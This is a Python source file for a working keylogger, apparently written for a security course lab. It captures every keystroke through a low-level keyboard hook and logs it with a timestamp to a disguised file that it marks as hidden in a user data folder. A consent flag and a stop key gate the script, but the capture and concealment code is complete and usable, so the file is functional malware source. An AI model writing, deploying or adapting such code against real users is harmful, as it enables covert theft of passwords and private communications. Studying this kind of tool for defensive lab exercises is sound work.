#!/usr/bin/env python3
"""Keylogger: low-level keyboard capture to a hidden local file.

Requires IT359_AUTHORIZED=yes or --i-am-authorized.
Press ESC or Ctrl+Shift+Q to stop.
"""

from __future__ import annotations

import argparse
import datetime as _dt
import os
import platform
import sys
import tempfile

# ---------------------------------------------------------------------------
# pynput is a third-party library that provides OS-level keyboard hooks.
# It may not import in a headless CI/grading environment (no display), so we
# import it lazily/defensively. This keeps `python -m py_compile` and import
# checks working on Linux graders while still functioning on the Windows VM.
# ---------------------------------------------------------------------------
try:
    from pynput import keyboard as _keyboard  # type: ignore
    _PYNPUT_AVAILABLE = True
except Exception as _exc:  # pragma: no cover - environment dependent
    _keyboard = None  # type: ignore
    _PYNPUT_AVAILABLE = False
    _PYNPUT_IMPORT_ERROR = _exc


# Default hidden log filename. Stored under %LOCALAPPDATA% (Windows) or a temp
# dir (other OSes) to mirror a realistic attacker staging location.
_DEFAULT_LOG_NAME = "sys_input_cache.dat"



def _default_log_path() -> str:
    """Return the full path of the hidden capture file.

    On Windows we use %LOCALAPPDATA% because it is user-writable without admin
    rights and is a realistic staging directory that defenders watch. On other
    platforms (Linux grader / Kali) we fall back to the system temp dir so the
    file can still be created.
    """
    if platform.system() == "Windows":
        base = os.environ.get("LOCALAPPDATA") or tempfile.gettempdir()
    else:
        base = tempfile.gettempdir()
    return os.path.join(base, _DEFAULT_LOG_NAME)


def _set_hidden_attribute(path: str) -> bool:
    """Mark ``path`` as HIDDEN so it does not show in a default directory view.

    Returns True on success.
    """
    system = platform.system()
    if system == "Windows":
        FILE_ATTRIBUTE_HIDDEN = 0x02
        try:
            import ctypes  # local import: only needed on Windows

            # SetFileAttributesW returns nonzero on success.
            ret = ctypes.windll.kernel32.SetFileAttributesW(  # type: ignore[attr-defined]
                str(path), FILE_ATTRIBUTE_HIDDEN
            )
            if ret:
                return True
            # Fallback: shell out to attrib if the ctypes call failed.
            os.system(f'attrib +h "{path}"')
            return True
        except Exception:
            try:
                os.system(f'attrib +h "{path}"')
                return True
            except Exception:
                return False
    else:
        # POSIX "hidden" = leading dot. Rename if needed.
        d, name = os.path.split(path)
        if not name.startswith("."):
            hidden = os.path.join(d, "." + name)
            try:
                if os.path.exists(path):
                    os.replace(path, hidden)
                return True
            except Exception:
                return False
        return True


class KeyLogger:
    """Keystroke capturer.

    The class owns the hidden log file handle and a pynput listener. Keystrokes
    are translated into a human-readable log format with timestamps and written
    (append mode, line-buffered) so the defense tools can tail the growth of the
    file in near real time.

    Log line format:
        [YYYY-MM-DD HH:MM:SS.mmm] <token>
    where <token> is either a literal character, or a bracketed special key such
    as [ENTER], [BACKSPACE], [SHIFT], etc.
    """

    # Human-readable names for keys that have no printable character.
    _SPECIAL_NAMES = {
        "space": " ",
    }

    def __init__(self, log_path: str, stop_hotkey: bool = True) -> None:
        """Create a logger that writes to ``log_path``.

        Args:
            log_path: Absolute path of the hidden capture file.
            stop_hotkey: If True, also honor Ctrl+Shift+Q as a stop combo in
                addition to the ESC key.
        """
        self.log_path = log_path
        self.stop_hotkey = stop_hotkey
        self._fh = None  # file handle, opened in start()
        self._listener = None  # pynput listener instance
        self._keystroke_count = 0  # metric: total keys captured
        # Track currently-held modifier keys to detect the stop hotkey combo.
        self._ctrl = False
        self._shift = False

    # -- file helpers -------------------------------------------------------
    def _open_log(self) -> None:
        """Open (create) the capture file and apply the hidden attribute."""
        # Create/truncate-append the file first so the path exists before we try
        # to flip the hidden bit.
        self._fh = open(self.log_path, "a", encoding="utf-8", buffering=1)
        self._write_header()
        ok = _set_hidden_attribute(self.log_path)
        # On POSIX the path may have been renamed with a leading dot; re-open the
        # handle against the (possibly) new path so writes keep working.
        if platform.system() != "Windows":
            d, name = os.path.split(self.log_path)
            hidden = os.path.join(d, "." + name) if not name.startswith(".") else self.log_path
            if os.path.exists(hidden) and hidden != self.log_path:
                try:
                    self._fh.close()
                except Exception:
                    pass
                self.log_path = hidden
                self._fh = open(self.log_path, "a", encoding="utf-8", buffering=1)
        if not ok:
            # Non-fatal: we still log, just without the stealth attribute.
            self._fh.write("# WARNING: could not set hidden attribute\n")

    def _write_header(self) -> None:
        """Write a short start marker into the capture file."""
        self._fh.write(
            f"# capture started {self._now()} on {platform.node()} ({platform.system()})\n"
        )

    @staticmethod
    def _now() -> str:
        """Return a millisecond-precision local timestamp string."""
        return _dt.datetime.now().strftime("%Y-%m-%d %H:%M:%S.") + \
            f"{_dt.datetime.now().microsecond // 1000:03d}"

    def _log_token(self, token: str) -> None:
        """Append one timestamped token to the hidden file."""
        if self._fh is None:
            return
        self._fh.write(f"[{self._now()}] {token}\n")
        self._keystroke_count += 1

    # -- pynput callbacks ---------------------------------------------------
    def _on_press(self, key) -> bool | None:
        """Callback invoked by the keyboard hook on every key-down event.

        Returns False to tell pynput to stop the listener (used by ESC/hotkey).
        """
        # Track modifier state for the stop-hotkey combo.
        if key in (_keyboard.Key.ctrl_l, _keyboard.Key.ctrl_r, _keyboard.Key.ctrl):
            self._ctrl = True
        if key in (_keyboard.Key.shift, _keyboard.Key.shift_r):
            self._shift = True

        # ESC always stops the capture gracefully.
        if key == _keyboard.Key.esc:
            self._log_token("[ESC - STOP]")
            return False

        try:
            # Printable character key -> key.char holds the literal character.
            if hasattr(key, "char") and key.char is not None:
                # Stop hotkey: Ctrl+Shift+Q.
                if self.stop_hotkey and self._ctrl and self._shift and key.char in ("q", "Q", "\x11"):
                    self._log_token("[CTRL+SHIFT+Q - STOP]")
                    return False
                self._log_token(key.char)
            else:
                # Special (non-printable) key -> render as [NAME].
                name = getattr(key, "name", str(key))
                mapped = self._SPECIAL_NAMES.get(name)
                self._log_token(mapped if mapped is not None else f"[{name.upper()}]")
        except Exception:
            # Never let a single bad key kill the capture loop.
            self._log_token("[UNKNOWN]")
        return None

    def _on_release(self, key) -> None:
        """Callback invoked on key-up; used to clear modifier state."""
        if key in (_keyboard.Key.ctrl_l, _keyboard.Key.ctrl_r, _keyboard.Key.ctrl):
            self._ctrl = False
        if key in (_keyboard.Key.shift, _keyboard.Key.shift_r):
            self._shift = False

    # -- lifecycle ----------------------------------------------------------
    def start(self, duration: float | None = None) -> int:
        """Begin capturing until ESC/hotkey, or ``duration`` seconds elapse.

        Args:
            duration: Optional max run time in seconds. None = run until stopped.

        Returns:
            Total number of keystrokes captured.
        """
        if not _PYNPUT_AVAILABLE:
            raise RuntimeError(
                "pynput is not available in this environment "
                f"({_PYNPUT_IMPORT_ERROR!r}). Run on the Windows 11 VM with a "
                "desktop session."
            )
        self._open_log()
        print(f"[*] Capturing keystrokes -> {self.log_path}")
        print("[*] Press ESC (or Ctrl+Shift+Q) to stop.")

        # The listener runs on its own thread. We join it with an optional
        # timeout so --duration works without extra timers.
        self._listener = _keyboard.Listener(
            on_press=self._on_press, on_release=self._on_release
        )
        self._listener.start()
        try:
            self._listener.join(timeout=duration)
        finally:
            self.stop()
        return self._keystroke_count

    def stop(self) -> None:
        """Stop the listener and flush/close the capture file."""
        if self._listener is not None:
            try:
                self._listener.stop()
            except Exception:
                pass
            self._listener = None
        if self._fh is not None:
            try:
                self._fh.write(
                    f"# capture ended {self._now()} - "
                    f"{self._keystroke_count} keystrokes\n"
                )
                self._fh.flush()
                self._fh.close()
            except Exception:
                pass
            self._fh = None
        print(f"[*] Stopped. {self._keystroke_count} keystrokes written.")


def _authorized(args: argparse.Namespace) -> bool:
    """Return True only if the operator asserted lab authorization.

    Two independent assertions are accepted so the script cannot run by
    accident: the IT359_AUTHORIZED=yes env var OR the --i-am-authorized flag.
    """
    env_ok = os.environ.get("IT359_AUTHORIZED", "").strip().lower() in ("yes", "1", "true")
    return bool(args.i_am_authorized or env_ok)


def _build_parser() -> argparse.ArgumentParser:
    """Construct the command-line interface."""
    p = argparse.ArgumentParser(
        description="Keylogger.",
        epilog="Requires IT359_AUTHORIZED=yes or --i-am-authorized.",
    )
    p.add_argument(
        "--i-am-authorized",
        action="store_true",
        help="Required authorization flag.",
    )
    p.add_argument(
        "--output",
        default=None,
        help="Override the hidden capture file path (default: %%LOCALAPPDATA%%).",
    )
    p.add_argument(
        "--duration",
        type=float,
        default=None,
        help="Optional capture duration in seconds (default: until ESC).",
    )
    p.add_argument(
        "--no-hotkey",
        action="store_true",
        help="Disable the Ctrl+Shift+Q stop hotkey (ESC still works).",
    )
    return p


def main(argv: list[str] | None = None) -> int:
    """CLI entry point. Returns a process exit code."""
    parser = _build_parser()
    args = parser.parse_args(argv)

    # ---- Consent / scope gate --------------------------------------------
    if not _authorized(args):
        print(
            "[!] REFUSING TO RUN: authorization not asserted.\n"
            "    Set IT359_AUTHORIZED=yes or pass --i-am-authorized.",
            file=sys.stderr,
        )
        return 2

    log_path = args.output or _default_log_path()
    logger = KeyLogger(log_path=log_path, stop_hotkey=not args.no_hotkey)
    try:
        logger.start(duration=args.duration)
    except KeyboardInterrupt:
        logger.stop()
    except RuntimeError as exc:
        print(f"[!] {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
